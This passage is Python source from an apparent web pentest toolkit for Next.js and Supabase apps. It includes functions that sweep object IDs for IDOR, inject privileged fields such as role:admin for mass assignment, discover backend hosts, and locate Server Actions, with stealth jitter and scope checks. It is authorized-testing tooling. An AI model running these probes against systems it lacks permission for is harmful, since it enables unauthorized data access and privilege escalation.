        out["findings"].append({"sev": "high", "what": "Source maps expose original code", "where": [m["map"] for m in d["source_pull"].get("maps_pulled", [])][:5]})
    ur = d["route_probe"].get("unauth_reachable", [])
    if ur:
        out["findings"].append({"sev": "high", "what": "Routes reachable without auth", "where": [x["route"] for x in ur][:10]})
    if d["supabase_probe"].get("verdict") == "readable":
        out["findings"].append({"sev": "critical", "what": "Supabase anon key reads tables (RLS gap)", "where": d["supabase_probe"].get("supabase_host")})
    if d["middleware_bypass"].get("possible_bypasses"):
        out["findings"].append({"sev": "high", "what": "Middleware bypass", "where": d["middleware_bypass"]["possible_bypasses"][:5]})
    if d["cache_poison"].get("verdict") == "POISONED":
        out["findings"].append({"sev": "high", "what": "Cache poisoning", "where": d["cache_poison"].get("header")})
    if d["auth_race"].get("bypass_count"):
        out["findings"].append({"sev": "high", "what": "Auth race -- forged cookie got 200", "where": d["auth_race"].get("url")})
    out["verdict"] = "findings" if out["findings"] else "clean"
    return out

# ===== Backend discovery + authenticated attack surface =====
_HOST_RE = re.compile(r"https?://([a-zA-Z0-9][a-zA-Z0-9.-]{1,80}\.[a-zA-Z]{2,24})")
_NEXTPUB_RE = re.compile(r"NEXT_PUBLIC_[A-Z0-9_]{2,60}")
_ACTION_RE = re.compile(r"\b[0-9a-f]{40}\b")
_NOISE_HOSTS = ("vercel.app", "vercel.com", "vercel-insights.com", "vercel-scripts.com",
                "fonts.googleapis.com", "fonts.gstatic.com", "w3.org", "schema.org",
                "googletagmanager.com", "google-analytics.com", "gstatic.com",
                "cloudflare.com", "jsdelivr.net", "unpkg.com")


def _connect_src(csp: str):
    if "connect-src" not in csp:
        return []
    seg = csp.split("connect-src", 1)[1].split(";", 1)[0]
    hosts = []
    for tok in seg.split():
        tok = tok.strip().strip("'").strip('"')
        if "." in tok and not tok.startswith(("'", "data:", "blob:")):
            hosts.append(tok.replace("https://", "").replace("http://", "").rstrip("/"))
    return hosts


def backend_discover(target: str) -> dict:
    """Find the real backend/data-layer the frontend calls -- WITHOUT touching it. Pulls the CSP
    connect-src, external origins in the JS bundle, and NEXT_PUBLIC_* vars, then lists candidate
    backend hosts to add to scope.yaml. Read-only, scope-locked, tunneled."""
    check(target)
    base = _base(target)
    self_host = urlparse(base).netloc
    out = {"base": base}
    with _c(target) as c:
        root = _get(c, base + "/", follow=True)
        html, _ = _landing(c, base)
        bundle = html
        for ch in sorted(set(_CHUNK_RE.findall(html)))[:6]:
            r = _get(c, base + ch, follow=True)
            if r is not None:
                bundle += r.text[:200000]
    csp = ""
    if root is not None:
        csp = root.headers.get("content-security-policy", "") or root.headers.get("content-security-policy-report-only", "")
    connect = _connect_src(csp)
    hosts = set(_HOST_RE.findall(bundle)) | set(connect)
    externals = sorted(h for h in hosts
                       if h != self_host and not any(h == n or h.endswith("." + n) for n in _NOISE_HOSTS))
    out["csp_connect_src"] = connect[:30]
    out["next_public_vars"] = sorted(set(_NEXTPUB_RE.findall(bundle)))[:40]
    out["external_hosts"] = externals[:40]
    out["candidate_backends"] = [h for h in externals if any(k in h for k in ("api", "app", "backend", "db", "supabase", "db.", "graphql", "data"))][:20] or externals[:10]
    out["verdict"] = "candidates-found" if externals else "none"
    out["note"] = "Candidate backend hosts are SEPARATE scope entries -- add the ones you own to scope.yaml to attack them. CSP connect-src is the authoritative list of what the frontend may call."
    return out


def server_action_probe(target: str) -> dict:
    """Detect Next.js App Router Server Actions (the real mutation seam) -- scans HTML/bundle for
    action IDs and POST forms. Report only; invoke via POST to the page with a Next-Action header.
    Read-only, scope-locked, tunneled."""
    check(target)
    base = _base(target)
    out = {"base": base}
    pages_with_actions = []
    action_ids = set()
    with _c(target) as c:
        for p in ("/", "/login", "/register", "/signup", "/dashboard"):
            r = _get(c, base + p, follow=True)
            if r is None or not r.text:
                continue
            t = r.text
            hits = set()
            if "formAction" in t or "$ACTION" in t or "next-action" in t.lower():
                hits |= set(_ACTION_RE.findall(t))
            if hits:
                pages_with_actions.append({"page": p, "action_ids": sorted(hits)[:10]})
                action_ids |= hits
        uses = "__next_f" in (_landing(c, base)[0])
    out["app_router"] = uses
    out["pages_with_server_actions"] = pages_with_actions
    out["action_ids_found"] = sorted(action_ids)[:20]
    out["verdict"] = "actions-found" if action_ids else "none"
    out["note"] = "Invoke a Server Action: POST to the page URL with header 'Next-Action: <id>' and a multipart body. Test each for missing auth / IDOR on the mutation it performs."
    return out

_PRIV_KEYS = ("role", "isadmin", "admin", "is_admin", "verified", "isverified", "plan",
              "tier", "tenant", "org", "owner", "permissions", "scopes", "credits", "balance")


def idor_hunt(target: str, endpoint: str, cookie: str = "", start: int = 1, count: int = 10) -> dict:
    """ACTIVE (authenticated): sweep an object endpoint across an ID range with YOUR session cookie.
    Distinct 200 bodies across IDs = missing object-level authz (BOLA/IDOR). endpoint may contain
    {id} or the id is appended. Capped 50, scope-locked, tunneled."""
    check(target)
    base = _base(target)
    endpoint = (endpoint or "").strip()
    if not endpoint:
        return {"verdict": "error", "error": "endpoint required, e.g. /api/user/{id}"}
    try:
        start = int(start or 1)
        count = max(1, min(int(count or 10), 50))
    except (TypeError, ValueError):
        start, count = 1, 10
    hdr = {"cookie": cookie} if cookie else None
    out = {"base": base, "endpoint": endpoint, "authenticated": bool(cookie)}
    rows = []
    with _c(target) as c:
        for i in range(start, start + count):
            path = endpoint.replace("{id}", str(i)) if "{id}" in endpoint else endpoint.rstrip("/") + "/" + str(i)
            r = _get(c, base + path, hdr=hdr)
            if r is not None:
                rows.append({"id": i, "status": r.status_code, "len": len(r.content)})
    ok = [x for x in rows if x["status"] == 200]
    distinct_lens = len(set(x["len"] for x in ok))
    out["probe"] = rows
    out["ok_count"] = len(ok)
    out["distinct_200_bodies"] = distinct_lens
    out["verdict"] = "possible-idor" if len(ok) >= 2 and distinct_lens >= 2 else "review"
    out["note"] = ("Multiple IDs returned distinct 200 bodies with one session -- likely missing object-level authz (BOLA/IDOR). Confirm the data belongs to other users/tenants."
                   if out["verdict"] == "possible-idor" else "No obvious cross-object read; try a different endpoint or a second account.")
    return out


def mass_assign(target: str, endpoint: str, cookie: str = "", body: str = "", method: str = "POST") -> dict:
    """ACTIVE (authenticated): POST/PUT your full body (with extra privileged fields added, e.g.
    role:admin) and report whether privileged-looking keys are accepted/echoed. Supply a valid
    body JSON including the injected fields. Scope-locked, tunneled."""
    check(target)
    base = _base(target)
    endpoint = (endpoint or "").strip()
    if not endpoint:
        return {"verdict": "error", "error": "endpoint required, e.g. /api/profile"}
    try:
        payload = _json.loads(body) if body else {}
    except Exception:
        return {"verdict": "error", "error": "body must be valid JSON"}
    method = (method or "POST").upper()
    url = base + endpoint
    check(url)
    hdr = {"content-type": "application/json"}
    if cookie:
        hdr["cookie"] = cookie
    injected = [k for k in payload if k.lower() in _PRIV_KEYS]
    out = {"base": base, "endpoint": endpoint, "method": method, "injected_priv_keys": injected}
    try:
        stealth.jitter()
        r = safehttp.request(method, url, timeout=HTTP_TIMEOUT, follow_redirects=False,
                             json=payload, headers=stealth.headers(hdr))
        txt = (r.text or "")[:4000]
        echoed = [k for k in injected if ('"' + k + '"') in txt]
        out["status"] = r.status_code
        out["body_head"] = txt[:600]
        out["privileged_keys_echoed"] = echoed
        out["verdict"] = "possible-mass-assign" if (r.status_code < 300 and echoed) else "review"
        out["note"] = ("Server accepted and echoed a privileged field you set -- possible mass assignment / privilege escalation. Verify it persisted."
                       if out["verdict"] == "possible-mass-assign" else "Privileged fields not clearly accepted; check persistence manually.")
    except Exception as e:
        out["verdict"] = "error"
        out["error"] = e.__class__.__name__
    return out